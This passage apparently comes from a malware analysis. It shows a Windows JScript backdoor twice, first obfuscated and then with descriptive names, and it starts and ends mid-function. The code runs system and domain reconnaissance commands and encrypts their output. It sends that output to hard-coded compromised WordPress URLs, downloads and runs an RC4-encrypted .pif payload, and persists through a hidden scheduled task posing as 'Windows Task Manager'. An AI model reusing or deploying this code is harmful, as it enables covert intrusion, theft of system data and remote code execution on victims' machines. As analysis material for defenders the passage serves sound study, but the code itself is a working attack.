    var Rj3c = "";
    var OKpB = "";
    for (var i = 0; i < XngP.length; ++i) {
        var B8wU = XngP.charCodeAt(i);
        var LUxg = B8wU.toString(2);
        while (LUxg.length < (y1qa ? 8 : 16))
            LUxg = "0" + LUxg;
        OKpB += LUxg;
        while (OKpB.length >= 6) {
            var vjUu = OKpB.slice(0, 6);
            OKpB = OKpB.slice(6);
            Rj3c += this.char_set.charAt(parseInt(vjUu, 2));
        }
    }
    if (OKpB) {
        while (OKpB.length < 6) OKpB += "0";
        Rj3c += this.char_set.charAt(parseInt(OKpB, 2));
    }
    while (Rj3c.length % (y1qa ? 4 : 8) != 0)
        Rj3c += "=";
    return Rj3c;
}

var b92A = [];
b92A['C7'] = '80';
b92A['FC'] = '81';
b92A['E9'] = '82';
b92A['E2'] = '83';
b92A['E4'] = '84';
b92A['E0'] = '85';
b92A['E5'] = '86';
b92A['E7'] = '87';
b92A['EA'] = '88';
b92A['EB'] = '89';
b92A['E8'] = '8A';
b92A['EF'] = '8B';
b92A['EE'] = '8C';
b92A['EC'] = '8D';
b92A['C4'] = '8E';
b92A['C5'] = '8F';
b92A['C9'] = '90';
b92A['E6'] = '91';
b92A['C6'] = '92';
b92A['F4'] = '93';
b92A['F6'] = '94';
b92A['F2'] = '95';
b92A['FB'] = '96';
b92A['F9'] = '97';
b92A['FF'] = '98';
b92A['D6'] = '99';
b92A['DC'] = '9A';
b92A['A2'] = '9B';
b92A['A3'] = '9C';
b92A['A5'] = '9D';
b92A['20A7'] = '9E';
b92A['192'] = '9F';
b92A['E1'] = 'A0';
b92A['ED'] = 'A1';
b92A['F3'] = 'A2';
b92A['FA'] = 'A3';
b92A['F1'] = 'A4';
b92A['D1'] = 'A5';
b92A['AA'] = 'A6';
b92A['BA'] = 'A7';
b92A['BF'] = 'A8';
b92A['2310'] = 'A9';
b92A['AC'] = 'AA';
b92A['BD'] = 'AB';
b92A['BC'] = 'AC';
b92A['A1'] = 'AD';
b92A['AB'] = 'AE';
b92A['BB'] = 'AF';
b92A['2591'] = 'B0';
b92A['2592'] = 'B1';
b92A['2593'] = 'B2';
b92A['2502'] = 'B3';
b92A['2524'] = 'B4';
b92A['2561'] = 'B5';
b92A['2562'] = 'B6';
b92A['2556'] = 'B7';
b92A['2555'] = 'B8';
b92A['2563'] = 'B9';
b92A['2551'] = 'BA';
b92A['2557'] = 'BB';
b92A['255D'] = 'BC';
b92A['255C'] = 'BD';
b92A['255B'] = 'BE';
b92A['2510'] = 'BF';
b92A['2514'] = 'C0';
b92A['2534'] = 'C1';
b92A['252C'] = 'C2';
b92A['251C'] = 'C3';
b92A['2500'] = 'C4';
b92A['253C'] = 'C5';
b92A['255E'] = 'C6';
b92A['255F'] = 'C7';
b92A['255A'] = 'C8';
b92A['2554'] = 'C9';
b92A['2569'] = 'CA';
b92A['2566'] = 'CB';
b92A['2560'] = 'CC';
b92A['2550'] = 'CD';
b92A['256C'] = 'CE';
b92A['2567'] = 'CF';
b92A['2568'] = 'D0';
b92A['2564'] = 'D1';
b92A['2565'] = 'D2';
b92A['2559'] = 'D3';
b92A['2558'] = 'D4';
b92A['2552'] = 'D5';
b92A['2553'] = 'D6';
b92A['256B'] = 'D7';
b92A['256A'] = 'D8';
b92A['2518'] = 'D9';
b92A['250C'] = 'DA';
b92A['2588'] = 'DB';
b92A['2584'] = 'DC';
b92A['258C'] = 'DD';
b92A['2590'] = 'DE';
b92A['2580'] = 'DF';
b92A['3B1'] = 'E0';
b92A['DF'] = 'E1';
b92A['393'] = 'E2';
b92A['3C0'] = 'E3';
b92A['3A3'] = 'E4';
b92A['3C3'] = 'E5';
b92A['B5'] = 'E6';
b92A['3C4'] = 'E7';
b92A['3A6'] = 'E8';
b92A['398'] = 'E9';
b92A['3A9'] = 'EA';
b92A['3B4'] = 'EB';
b92A['221E'] = 'EC';
b92A['3C6'] = 'ED';
b92A['3B5'] = 'EE';
b92A['2229'] = 'EF';
b92A['2261'] = 'F0';
b92A['B1'] = 'F1';
b92A['2265'] = 'F2';
b92A['2264'] = 'F3';
b92A['2320'] = 'F4';
b92A['2321'] = 'F5';
b92A['F7'] = 'F6';
b92A['2248'] = 'F7';
b92A['B0'] = 'F8';
b92A['2219'] = 'F9';
b92A['B7'] = 'FA';
b92A['221A'] = 'FB';
b92A['207F'] = 'FC';
b92A['B2'] = 'FD';
b92A['25A0'] = 'FE';
b92A['A0'] = 'FF';

function TfOh() {
    var ayuh = Math.ceil(Math.random() * 10 + 25);
    var name = String.fromCharCode(Math.ceil(Math.random() * 24 + 65));
    var dc9V = WScript.CreateObject("WScript.Network");
    w5mY = dc9V.UserName;
    for (var count = 0; count < ayuh; count++) {
        switch (Math.ceil(Math.random() * 3)) {
            case 1:
                name = name + Math.ceil(Math.random() * 8);
                break;
            case 2:
                name = name + String.fromCharCode(Math.ceil(Math.random() * 24 + 97));
                break;
            default:
                name = name + String.fromCharCode(Math.ceil(Math.random() * 24 + 65));
                break;
        }
    }
    return name;
}

var wyKN = Blgx(bIdG());
try {
    var WE86 = bIdG();
    rGcR();
    jSm8();
} catch (e) {
    WScript.Quit();
}

function jSm8() {
    var c9lr = Fv6b();
    while (true) {
        for (var i = 0; i < CKpR.length; i++) {
            var Ysyo = CKpR[i];
            var f3cb = XEWG(Ysyo, c9lr);
            switch (f3cb) {
                case "good":
                    break;
                case "exit":
                    WScript.Quit();
                    break;
                case "work":
                    XBL3(Ysyo);
                    break;
                case "fail":
                    tbMu();
                    break;
                default:
                    break;
            }
            TfOh();
        }
        WScript.Sleep((Math.random() * 300 + 3600) * 1000);
    }
}

function bIdG() {
    var spq3 = this['\u0041\u0063\u0074i\u0076eX\u004F\u0062j\u0065c\u0074'];
    var zBVv = new spq3('\u0057\u0053cr\u0069\u0070\u0074\u002E\u0053he\u006C\u006C');
    return zBVv;
}

function XBL3(B_TG) {
    var YIme = wyKN + LIxF.substring(0, LIxF.length - 2) + "pif";
    var Kpxo = new ActiveXObject("MSXML2.XMLHTTP");
    Kpxo.OPEN("post", B_TG, false);
    Kpxo.SETREQUESTHEADER("user-agent:", "Mozilla/5.0 (Windows NT 6.1; Win64; x64); " + Sz8k());
    Kpxo.SETREQUESTHEADER("content-type:", "application/octet-stream");
    Kpxo.SETREQUESTHEADER("content-length:", "4");
    Kpxo.SEND("work");
    if (QUjy.FILEEXISTS(YIme)) {
        QUjy.DELETEFILE(YIme);
    }
    if (Kpxo.STATUS == 200) {
        var m3mH = new ActiveXObject("ADODB.STREAM");
        m3mH.TYPE = 1;
        m3mH.OPEN();
        m3mH.WRITE(Kpxo.responseBody);
        m3mH.Position = 0;
        m3mH.Type = 2;
        m3mH.CharSet = "437";
        var c0xi = m3mH.ReadText(m3mH.Size);
        var ptF0 = FXx9("2f532d6baec3d0ec7b1f98aed4774843", cz_b(c0xi));
        NoRS(ptF0, YIme);
        m3mH.Close();
    }
    var ruGx = TfOh();
    c5ae(YIme, B_TG);
    WScript.Sleep(30000);
    QUjy.DELETEFILE(YIme);
}

function tbMu() {
    QUjy.DELETEFILE(WScript.SCRIPTFULLNAME);
    eV_C("TaskManager", "Windows Task Manager", w5mY, v_FileName, "EzZETcSXyKAdF_e5I2i1", wyKN, false);
    KhDn("TaskManager");
    WScript.Quit();
}

function XEWG(uXHK, hm2j) {
    try {
        var Kpxo = new ActiveXObject("MSXML2.XMLHTTP");
        Kpxo.OPEN("post", uXHK, false);
        Kpxo.SETREQUESTHEADER("user-agent:", "Mozilla/5.0 (Windows NT 6.1; Win64; x64); " + Sz8k());
        Kpxo.SETREQUESTHEADER("content-type:", "application/octet-stream");
        var rRi3 = hLit(hm2j, true);
        Kpxo.SETREQUESTHEADER("content-length:", rRi3.length);
        Kpxo.SEND(rRi3);
        return Kpxo.responseText;
    } catch (e) {
        return "";
    }
}

function Sz8k() {
    var n9mV = "";
    var dc9V = WScript.CreateObject("WScript.Network");
    var rRi3 = tpO8 + dc9V.ComputerName + w5mY;
    for (var i = 0; i < 16; i++) {
        var YsXA = 0
        for (var j = i; j < rRi3.length - 1; j++) {
            YsXA = YsXA ^ rRi3.charCodeAt(j);
        }
        YsXA = (YsXA % 10);
        n9mV = n9mV + YsXA.toString(10);
    }
    n9mV = n9mV + tpO8;
    return n9mV;
}

function rGcR() {
    v_FileName = wyKN + LIxF.substring(0, LIxF.length - 2) + "js";
    QUjy.COPYFILE(WScript.ScriptFullName, wyKN + LIxF);
    var HFp7 = (Math.random() * 150 + 350) * 1000;
    WScript.Sleep(HFp7);
    eV_C("TaskManager", "Windows Task Manager", w5mY, v_FileName, "EzZETcSXyKAdF_e5I2i1", wyKN, true);
}

function Fv6b() {
    var m_Rr = wyKN + "~dat.tmp";
    for (var i = 0; i < auME.length; i++) {
        WE86.Run("cmd.exe /c " + auME[i] + "\x22" + m_Rr + "\x22", 0, true);
    }
    var nRVN = UspD(m_Rr);
    WScript.Sleep(1000);
    QUjy.DELETEFILE(m_Rr);
    return FXx9("2f532d6baec3d0ec7b1f98aed4774843", nRVN);
}

function c5ae(YIme, B_TG) {
    try {
        if (QUjy.FILEEXISTS(YIme)) {
            WE86.Run("\x22" + YIme + "\x22");
        }
    } catch (e) {
        var Kpxo = new ActiveXObject("MSXML2.XMLHTTP");
        Kpxo.OPEN("post", B_TG, false);
        var ePMy = "error";
        Kpxo.SETREQUESTHEADER("user-agent:", "Mozilla/5.0 (Windows NT 6.1; Win64; x64); " + Sz8k());
        Kpxo.SETREQUESTHEADER("content-type:", "application/octet-stream");
        Kpxo.SETREQUESTHEADER("content-length:", ePMy.length);
        Kpxo.SEND(ePMy);
        return "";
    }
}

function RPbY(r_X5) {
    var w8rG = "0123456789ABCDEF";
    var yjrw = w8rG.substr(r_X5 & 15, 1);
    while (r_X5 > 15) {
        r_X5 >>>= 4;
        yjrw = w8rG.substr(r_X5 & 15, 1) + yjrw;
    }
    return yjrw;
}

function NptO(jlEi) {
    return parseInt(jlEi, 16);
}

function eV_C(Bjmr, RT6x, O7Ec, YBwP, T9Px, egNr, rmGH) {
    try {
        var BGfI = WScript.CreateObject("Schedule.Service");
        BGfI.Connect();
        var w2cQ = BGfI.GetFolder("WPD");
        var xSm3 = BGfI.NewTask(0);
        xSm3.Principal.UserId = O7Ec;
        xSm3.Principal.LogonType = 6;
        var wK2F = xSm3.RegistrationInfo;
        wK2F.Description = RT6x;
        wK2F.Author = O7Ec;
        var aYbx = xSm3.Settings;
        aYbx.Enabled = true;
        aYbx.StartWhenAvailable = true;
        aYbx.Hidden = rmGH;
        var oSP7 = "2015-07-12T11:47:24";
        var svaG = "2020-03-21T08:00:00";
        var LDoN = xSm3.Triggers;
        var r9EC = LDoN.Create(9);
        r9EC.StartBoundary = oSP7;
        r9EC.EndBoundary = svaG;
        r9EC.Id = "LogonTriggerId";
        r9EC.UserId = O7Ec;
        r9EC.Enabled = true;
        var gQu9 = xSm3.Actions.Create(0);
        gQu9.Path = YBwP;
        gQu9.Arguments = T9Px;
        gQu9.WorkingDirectory = egNr;
        w2cQ.RegisterTaskDefinition(Bjmr, xSm3, 6, "", "", 3);
        return true;
    } catch (Err) {
        return false;
    }
}

function KhDn(Bjmr) {
    try {
        var UGgw = false;
        var BGfI = WScript.CreateObject("Schedule.Service");
        BGfI.Connect()


        var w2cQ = BGfI.GetFolder("WPD");
        var FLs6 = w2cQ.GetTasks(0);
        if (FLs6.count >= 0) {
            var gk1H = new Enumerator(FLs6);
            for (; !gk1H.atEnd(); gk1H.moveNext()) {
                if (gk1H.item().name == Bjmr) {
                    w2cQ.DeleteTask(Bjmr, 0);
                    UGgw = true;
                }
            }
        }
    } catch (Err) {
        return false;
    }
}

function cz_b(S3Ws) {
    var n9mV = [];
    var mvAu = S3Ws.length;
    for (var i = 0; i < mvAu; i++) {
        var wtVX = S3Ws.charCodeAt(i);
        if (wtVX >= 128) {
            var h = b92A['' + RPbY(wtVX)];
            wtVX = NptO(h);
        }
        n9mV.push(wtVX);
    }
    return n9mV;
}

function NoRS(ExY2, igeK) {
    var m3mH = WScript.CreateObject("ADODB.Stream");
    m3mH.type = 2;
    m3mH.Charset = "iso-8859-1";
    m3mH.Open();
    m3mH.WriteText(ExY2);
    m3mH.Flush();
    m3mH.Position = 0;
    m3mH.SaveToFile(igeK, 2);
    m3mH.close();
}

function Blgx(gaWo) {
    wyKN = "c:\x5cUsers\x5c" + w5mY + "\x5cAppData\x5cLocal\x5cMicrosoft\x5cWindows\x5c";
    if (!QUjy.FOLDEREXISTS(wyKN))
        wyKN = "c:\x5cUsers\x5c" + w5mY + "\x5cAppData\x5cLocal\x5cTemp\x5c";
    if (!QUjy.FOLDEREXISTS(wyKN))
        wyKN = "c:\x5cDocuments and Settings\x5c" + w5mY + "\x5cApplication Data\x5cMicrosoft\x5cWindows\x5c";
    return wyKN
}

function FXx9(Z_3F, VMd7) {
    var NNSX = [];
    var JDro = 0;
    var KagY;
    var n9mV = '';
    for (var i = 0; i < 256; i++) {
        NNSX[i] = i;
    }
    for (var i = 0; i < 256; i++) {
        JDro = (JDro + NNSX[i] + Z_3F.charCodeAt(i % Z_3F.length)) % 256;
        KagY = NNSX[i];
        NNSX[i] = NNSX[JDro];
        NNSX[JDro] = KagY;
    }
    var i = 0;
    var JDro = 0;
    for (var y = 0; y < VMd7.length; y++) {
        i = (i + 1) % 256;
        JDro = (JDro + NNSX[i]) % 256;
        KagY = NNSX[i];
        NNSX[i] = NNSX[JDro];
        NNSX[JDro] = KagY;
        n9mV += String.fromCharCode(VMd7[y] ^ NNSX[(NNSX[i] + NNSX[JDro]) % 256]);
    }
    return n9mV;
}
```

```js
function get_encoded_file_content (filepath) {
    var stream_reader = WScript.CreateObject("ADODB.Stream")
    stream_reader.Type = 2;
    stream_reader.CharSet = '437';
    stream_reader.Open();
    stream_reader.LoadFromFile(filepath);
    var file_content = stream_reader.ReadText;
    stream_reader.Close();
    return custom_encoding(file_content);
}

var wordpress_links = new Array("http://www.saipadiesel124.com/wp-content/plugins/imsanity/tmp.php", "http://www.folk-cantabria.com/wp-content/plugins/wp-statistics/includes/classes/gallery_create_page_field.php");
var stage_identifier = "w3LxnRSbJcqf8HrU";
var commands = new Array("systeminfo > ", "net view >> ", "net view /domain >> ", "tasklist /v >> ", "gpresult /z >> ", "netstat -nao >> ", "ipconfig /all >> ", "arp -a >> ", "net share >> ", "net use >> ", "net user >> ", "net user administrator >> ", "net user /domain >> ", "net user administrator /domain >> ", "set  >> ", "dir %systemdrive%\x5cUsers\x5c*.* >> ", "dir %userprofile%\x5cAppData\x5cRoaming\x5cMicrosoft\x5cWindows\x5cRecent\x5c*.* >> ", "dir %userprofile%\x5cDesktop\x5c*.* >> ", "tasklist /fi \x22modules eq wow64.dll\x22  >> ", "tasklist /fi \x22modules ne wow64.dll\x22 >> ", "dir \x22%programfiles(x86)%\x22 >> ", "dir \x22%programfiles%\x22 >> ", "dir %appdata% >>");
var filesystem_object = new ActiveXObject("Scripting.FileSystemObject");
var script_name = WScript.ScriptName;
var username = "";
var random_id = set_username_and_get_random_id();

function encode_base64 (data, is_unicode) {
    char_set = "ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/";
    var encoded_data = "";
    var temp_value_to_encode = "";
    for (var i = 0; i < data.length; ++i) {
        var char_code = data.charCodeAt(i);
        var binary_char_code = char_code.toString(2);
        while (binary_char_code.length < (is_unicode ? 8 : 16))
            binary_char_code = "0" + binary_char_code;
        temp_value_to_encode += binary_char_code;
        while (temp_value_to_encode.length >= 6) {
            var first_6_bits = temp_value_to_encode.slice(0, 6);
            temp_value_to_encode = temp_value_to_encode.slice(6);
            encoded_data += this.char_set.charAt(parseInt(first_6_bits, 2));
        }
    }
    if (temp_value_to_encode) {
        while (temp_value_to_encode.length < 6) temp_value_to_encode += "0";
        encoded_data += this.char_set.charAt(parseInt(temp_value_to_encode, 2));
    }
    while (encoded_data.length % (is_unicode ? 4 : 8) != 0)
        encoded_data += "=";
    return encoded_data;
}

var special_encoding = [];
special_encoding['C7'] = '80';
special_encoding['FC'] = '81';
special_encoding['E9'] = '82';
special_encoding['E2'] = '83';
special_encoding['E4'] = '84';
special_encoding['E0'] = '85';
special_encoding['E5'] = '86';
special_encoding['E7'] = '87';
special_encoding['EA'] = '88';
special_encoding['EB'] = '89';
special_encoding['E8'] = '8A';
special_encoding['EF'] = '8B';
special_encoding['EE'] = '8C';
special_encoding['EC'] = '8D';
special_encoding['C4'] = '8E';
special_encoding['C5'] = '8F';
special_encoding['C9'] = '90';
special_encoding['E6'] = '91';
special_encoding['C6'] = '92';
special_encoding['F4'] = '93';
special_encoding['F6'] = '94';
special_encoding['F2'] = '95';
special_encoding['FB'] = '96';
special_encoding['F9'] = '97';
special_encoding['FF'] = '98';
special_encoding['D6'] = '99';
special_encoding['DC'] = '9A';
special_encoding['A2'] = '9B';
special_encoding['A3'] = '9C';
special_encoding['A5'] = '9D';
special_encoding['20A7'] = '9E';
special_encoding['192'] = '9F';
special_encoding['E1'] = 'A0';
special_encoding['ED'] = 'A1';
special_encoding['F3'] = 'A2';
special_encoding['FA'] = 'A3';
special_encoding['F1'] = 'A4';
special_encoding['D1'] = 'A5';
special_encoding['AA'] = 'A6';
special_encoding['BA'] = 'A7';
special_encoding['BF'] = 'A8';
special_encoding['2310'] = 'A9';
special_encoding['AC'] = 'AA';
special_encoding['BD'] = 'AB';
special_encoding['BC'] = 'AC';
special_encoding['A1'] = 'AD';
special_encoding['AB'] = 'AE';
special_encoding['BB'] = 'AF';
special_encoding['2591'] = 'B0';
special_encoding['2592'] = 'B1';
special_encoding['2593'] = 'B2';
special_encoding['2502'] = 'B3';
special_encoding['2524'] = 'B4';
special_encoding['2561'] = 'B5';
special_encoding['2562'] = 'B6';
special_encoding['2556'] = 'B7';
special_encoding['2555'] = 'B8';
special_encoding['2563'] = 'B9';
special_encoding['2551'] = 'BA';
special_encoding['2557'] = 'BB';
special_encoding['255D'] = 'BC';
special_encoding['255C'] = 'BD';
special_encoding['255B'] = 'BE';
special_encoding['2510'] = 'BF';
special_encoding['2514'] = 'C0';
special_encoding['2534'] = 'C1';
special_encoding['252C'] = 'C2';
special_encoding['251C'] = 'C3';
special_encoding['2500'] = 'C4';
special_encoding['253C'] = 'C5';
special_encoding['255E'] = 'C6';
special_encoding['255F'] = 'C7';
special_encoding['255A'] = 'C8';
special_encoding['2554'] = 'C9';
special_encoding['2569'] = 'CA';
special_encoding['2566'] = 'CB';
special_encoding['2560'] = 'CC';
special_encoding['2550'] = 'CD';
special_encoding['256C'] = 'CE';
special_encoding['2567'] = 'CF';
special_encoding['2568'] = 'D0';
special_encoding['2564'] = 'D1';
special_encoding['2565'] = 'D2';
special_encoding['2559'] = 'D3';
special_encoding['2558'] = 'D4';
special_encoding['2552'] = 'D5';
special_encoding['2553'] = 'D6';
special_encoding['256B'] = 'D7';
special_encoding['256A'] = 'D8';
special_encoding['2518'] = 'D9';
special_encoding['250C'] = 'DA';
special_encoding['2588'] = 'DB';
special_encoding['2584'] = 'DC';
special_encoding['258C'] = 'DD';
special_encoding['2590'] = 'DE';
special_encoding['2580'] = 'DF';
special_encoding['3B1'] = 'E0';
special_encoding['DF'] = 'E1';
special_encoding['393'] = 'E2';
special_encoding['3C0'] = 'E3';
special_encoding['3A3'] = 'E4';
special_encoding['3C3'] = 'E5';
special_encoding['B5'] = 'E6';
special_encoding['3C4'] = 'E7';
special_encoding['3A6'] = 'E8';
special_encoding['398'] = 'E9';
special_encoding['3A9'] = 'EA';
special_encoding['3B4'] = 'EB';
special_encoding['221E'] = 'EC';
special_encoding['3C6'] = 'ED';
special_encoding['3B5'] = 'EE';
special_encoding['2229'] = 'EF';
special_encoding['2261'] = 'F0';
special_encoding['B1'] = 'F1';
special_encoding['2265'] = 'F2';
special_encoding['2264'] = 'F3';
special_encoding['2320'] = 'F4';
special_encoding['2321'] = 'F5';
special_encoding['F7'] = 'F6';
special_encoding['2248'] = 'F7';
special_encoding['B0'] = 'F8';
special_encoding['2219'] = 'F9';
special_encoding['B7'] = 'FA';
special_encoding['221A'] = 'FB';
special_encoding['207F'] = 'FC';
special_encoding['B2'] = 'FD';
special_encoding['25A0'] = 'FE';
special_encoding['A0'] = 'FF';

function set_username_and_get_random_id () {
    var random_25_to_35 = Math.ceil(Math.random() * 10 + 25);
    var name = String.fromCharCode(Math.ceil(Math.random() * 24 + 65));
    var network_object = WScript.CreateObject("WScript.Network");
    username = network_object.UserName;
    for (var count = 0; count < random_25_to_35; count++) {
        switch (Math.ceil(Math.random() * 3)) {
            case 1:
                name = name + Math.ceil(Math.random() * 8);
                break;
            case 2:
                name = name + String.fromCharCode(Math.ceil(Math.random() * 24 + 97));
                break;
            default:
                name = name + String.fromCharCode(Math.ceil(Math.random() * 24 + 65));
                break;
        }
    }
    return name;
}

var microsoft_appdata_path = get_writable_directory(get_wscript_shell());
try {
    var wscript_shell = get_wscript_shell();
    wait_and_create_persistence_with_scheduled_task();
    run_mainloop();
} catch (e) {
    WScript.Quit();
}

function run_mainloop () {
    var encrypted_output_command = execute_comands_eonde_and_encrypt_output();
    while (true) {
        for (var i = 0; i < wordpress_links.length; i++) {
            var url = wordpress_links[i];
            var response_data = send_data_as_base64(url, encrypted_output_command);
            switch (response_data) {
                case "good":
                    break;
                case "exit":
                    WScript.Quit();
                    break;
                case "work":
                    execute_pif_file_from_server(url);
                    break;
                case "fail":
                    delete_persistence();
                    break;
                default:
                    break;
            }
            set_username_and_get_random_id();
        }
        WScript.Sleep((Math.random() * 300 + 3600) * 1000);
    }
}

function get_wscript_shell () {
    var active_x_object = this['\u0041\u0063\u0074i\u0076eX\u004F\u0062j\u0065c\u0074'];
    var wscript_shell = new active_x_object('\u0057\u0053cr\u0069\u0070\u0074\u002E\u0053he\u006C\u006C');
    return wscript_shell;
}

function execute_pif_file_from_server (B_TG) {
    var pif_script_filepath = microsoft_appdata_path + script_name.substring(0, script_name.length - 2) + "pif";
    var xml_http_object = new ActiveXObject("MSXML2.XMLHTTP");
    xml_http_object.OPEN("post", B_TG, false);
    xml_http_object.SETREQUESTHEADER("user-agent:", "Mozilla/5.0 (Windows NT 6.1; Win64; x64); " + get_unique_identifier());
    xml_http_object.SETREQUESTHEADER("content-type:", "application/octet-stream");
    xml_http_object.SETREQUESTHEADER("content-length:", "4");
    xml_http_object.SEND("work");
    if (filesystem_object.FILEEXISTS(pif_script_filepath)) {
        filesystem_object.DELETEFILE(pif_script_filepath);
    }
    if (xml_http_object.STATUS == 200) {
        var stream_reader = new ActiveXObject("ADODB.STREAM");
        stream_reader.TYPE = 1;
        stream_reader.OPEN();
        stream_reader.WRITE(xml_http_object.responseBody);
        stream_reader.Position = 0;
        stream_reader.Type = 2;
        stream_reader.CharSet = "437";
        var file_content = stream_reader.ReadText(stream_reader.Size);
        var decrypted_data_from_server = encrypt_rc4("2f532d6baec3d0ec7b1f98aed4774843", custom_encoding(file_content));
        write_data_in_file(decrypted_data_from_server, pif_script_filepath);
        stream_reader.Close();
    }
    var random_id = set_username_and_get_random_id();
    run_pif_file_or_send_error(pif_script_filepath, B_TG);
    WScript.Sleep(30000);
    filesystem_object.DELETEFILE(pif_script_filepath);
}

function delete_persistence () {
    filesystem_object.DELETEFILE(WScript.SCRIPTFULLNAME);
    create_sheduled_task("TaskManager", "Windows Task Manager", username, v_FileName, "EzZETcSXyKAdF_e5I2i1", microsoft_appdata_path, false);
    delete_task("TaskManager");
    WScript.Quit();
}

function send_data_as_base64 (url, data_to_send) {
    try {
        var xml_http_object = new ActiveXObject("MSXML2.XMLHTTP");
        xml_http_object.OPEN("post", url, false);
        xml_http_object.SETREQUESTHEADER("user-agent:", "Mozilla/5.0 (Windows NT 6.1; Win64; x64); " + get_unique_identifier());
        xml_http_object.SETREQUESTHEADER("content-type:", "application/octet-stream");
        var base64_data = encode_base64(data_to_send, true);
        xml_http_object.SETREQUESTHEADER("content-length:", base64_data.length);
        xml_http_object.SEND(base64_data);
        return xml_http_object.responseText;
    } catch (e) {
        return "";
    }
}

function get_unique_identifier () {
    var unique_identifier = "";
    var network_object = WScript.CreateObject("WScript.Network");
    var unique_data = stage_identifier + network_object.ComputerName + username;
    for (var i = 0; i < 16; i++) {
        var hash_character = 0
        for (var j = i; j < unique_data.length - 1; j++) {
            hash_character = hash_character ^ unique_data.charCodeAt(j);
        }
        hash_character = (hash_character % 10);
        unique_identifier = unique_identifier + hash_character.toString(10);
    }
    unique_identifier = unique_identifier + stage_identifier;
    return unique_identifier;
}

function wait_and_create_persistence_with_scheduled_task () {
    v_FileName = microsoft_appdata_path + script_name.substring(0, script_name.length - 2) + "js";
    filesystem_object.COPYFILE(WScript.ScriptFullName, microsoft_appdata_path + script_name);
    var random_350000_500000 = (Math.random() * 150 + 350) * 1000;
    WScript.Sleep(random_350000_500000);
    create_sheduled_task("TaskManager", "Windows Task Manager", username, v_FileName, "EzZETcSXyKAdF_e5I2i1", microsoft_appdata_path, true);
}

function execute_comands_eonde_and_encrypt_output () {
    var commands_output_filename = microsoft_appdata_path + "~dat.tmp";
    for (var i = 0; i < commands.length; i++) {
        wscript_shell.Run("cmd.exe /c " + commands[i] + "\x22" + commands_output_filename + "\x22", 0, true);
    }
    var encoded_file_content = get_encoded_file_content(commands_output_filename);
    WScript.Sleep(1000);
    filesystem_object.DELETEFILE(commands_output_filename);
    return encrypt_rc4("2f532d6baec3d0ec7b1f98aed4774843", encoded_file_content);
}

function run_pif_file_or_send_error (pif_script_filepath, B_TG) {
    try {
        if (filesystem_object.FILEEXISTS(pif_script_filepath)) {
            wscript_shell.Run("\x22" + pif_script_filepath + "\x22");
        }
    } catch (e) {
        var xml_http_object = new ActiveXObject("MSXML2.XMLHTTP");
        xml_http_object.OPEN("post", B_TG, false);
        var data_to_send = "error";
        xml_http_object.SETREQUESTHEADER("user-agent:", "Mozilla/5.0 (Windows NT 6.1; Win64; x64); " + get_unique_identifier());
        xml_http_object.SETREQUESTHEADER("content-type:", "application/octet-stream");
        xml_http_object.SETREQUESTHEADER("content-length:", data_to_send.length);
        xml_http_object.SEND(data_to_send);
        return "";
    }
}

function hexadecimal_encode (char_code) {
    var hexadecimal_characters = "0123456789ABCDEF";
    var hexadecimal_character_value = hexadecimal_characters.substr(char_code & 15, 1);
    while (char_code > 15) {
        char_code >>>= 4;
        hexadecimal_character_value = hexadecimal_characters.substr(char_code & 15, 1) + hexadecimal_character_value;
    }
    return hexadecimal_character_value;
}

function integer_character_value_from_hexadecimal (character_hexadecimal_value) {
    return parseInt(character_hexadecimal_value, 16);
}

function create_sheduled_task (scheduled_task_name, scheduled_task_description, username, script_filepath, script_arguments, working_directory, hide) {
    try {
        var scheduler = WScript.CreateObject("Schedule.Service");
        scheduler.Connect();
        var scheduler_malware_folder = scheduler.GetFolder("WPD");
        var malware_task = scheduler.NewTask(0);
        malware_task.Principal.UserId = username;
        malware_task.Principal.LogonType = 6;
        var task_informations = malware_task.RegistrationInfo;
        task_informations.Description = scheduled_task_description;
        task_informations.Author = username;
        var task_setting = malware_task.Settings;
        task_setting.Enabled = true;
        task_setting.StartWhenAvailable = true;
        task_setting.Hidden = hide;
        var start_task_datetime = "2015-07-12T11:47:24";
        var end_task_datetime = "2020-03-21T08:00:00";
        var task_trigger = malware_task.Triggers;
        var new_task_trigger = task_trigger.Create(9);
        new_task_trigger.StartBoundary = start_task_datetime;
        new_task_trigger.EndBoundary = end_task_datetime;
        new_task_trigger.Id = "LogonTriggerId";
        new_task_trigger.UserId = username;
        new_task_trigger.Enabled = true;
        var task_action = malware_task.Actions.Create(0);
        task_action.Path = script_filepath;
        task_action.Arguments = script_arguments;
        task_action.WorkingDirectory = working_directory;
        scheduler_malware_folder.RegisterTaskDefinition(scheduled_task_name, malware_task, 6, "", "", 3);
        return true;
    } catch (Err) {
        return false;
    }
}

function delete_task (scheduled_task_name) {
    try {
        var return_value = false;
        var scheduler = WScript.CreateObject("Schedule.Service");
        scheduler.Connect()


        var scheduler_malware_folder = scheduler.GetFolder("WPD");
        var tasks = scheduler_malware_folder.GetTasks(0);
        if (tasks.count >= 0) {
            var tasks_enumerator = new Enumerator(tasks);
            for (; !tasks_enumerator.atEnd(); tasks_enumerator.moveNext()) {
                if (tasks_enumerator.item().name == scheduled_task_name) {
                    scheduler_malware_folder.DeleteTask(scheduled_task_name, 0);
                    return_value = true;
                }
            }
        }
    } catch (Err) {
        return false;
    }
}

function custom_encoding (file_content) {
    var encoded_data = [];
    var data_length = file_content.length;
    for (var i = 0; i < data_length; i++) {
        var char_code = file_content.charCodeAt(i);
        if (char_code >= 128) {
            var encoded_char_code = special_encoding['' + hexadecimal_encode(char_code)];
            char_code = integer_character_value_from_hexadecimal(encoded_char_code);
        }
        encoded_data.push(char_code);
    }
    return encoded_data;
}

function write_data_in_file (data, filepath) {
    var stream_reader = WScript.CreateObject("ADODB.Stream");
    stream_reader.type = 2;
    stream_reader.Charset = "iso-8859-1";
    stream_reader.Open();
    stream_reader.WriteText(data);
    stream_reader.Flush();
    stream_reader.Position = 0;
    stream_reader.SaveToFile(filepath, 2);
    stream_reader.close();
}

function get_writable_directory (unused) {
    microsoft_appdata_path = "c:\x5cUsers\x5c" + username + "\x5cAppData\x5cLocal\x5cMicrosoft\x5cWindows\x5c";
    if (!filesystem_object.FOLDEREXISTS(microsoft_appdata_path))
        microsoft_appdata_path = "c:\x5cUsers\x5c" + username + "\x5cAppData\x5cLocal\x5cTemp\x5c";
    if (!filesystem_object.FOLDEREXISTS(microsoft_appdata_path))
        microsoft_appdata_path = "c:\x5cDocuments and Settings\x5c" + username + "\x5cApplication Data\x5cMicrosoft\x5cWindows\x5c";
    return microsoft_appdata_path
}

function encrypt_rc4 (key, data) {
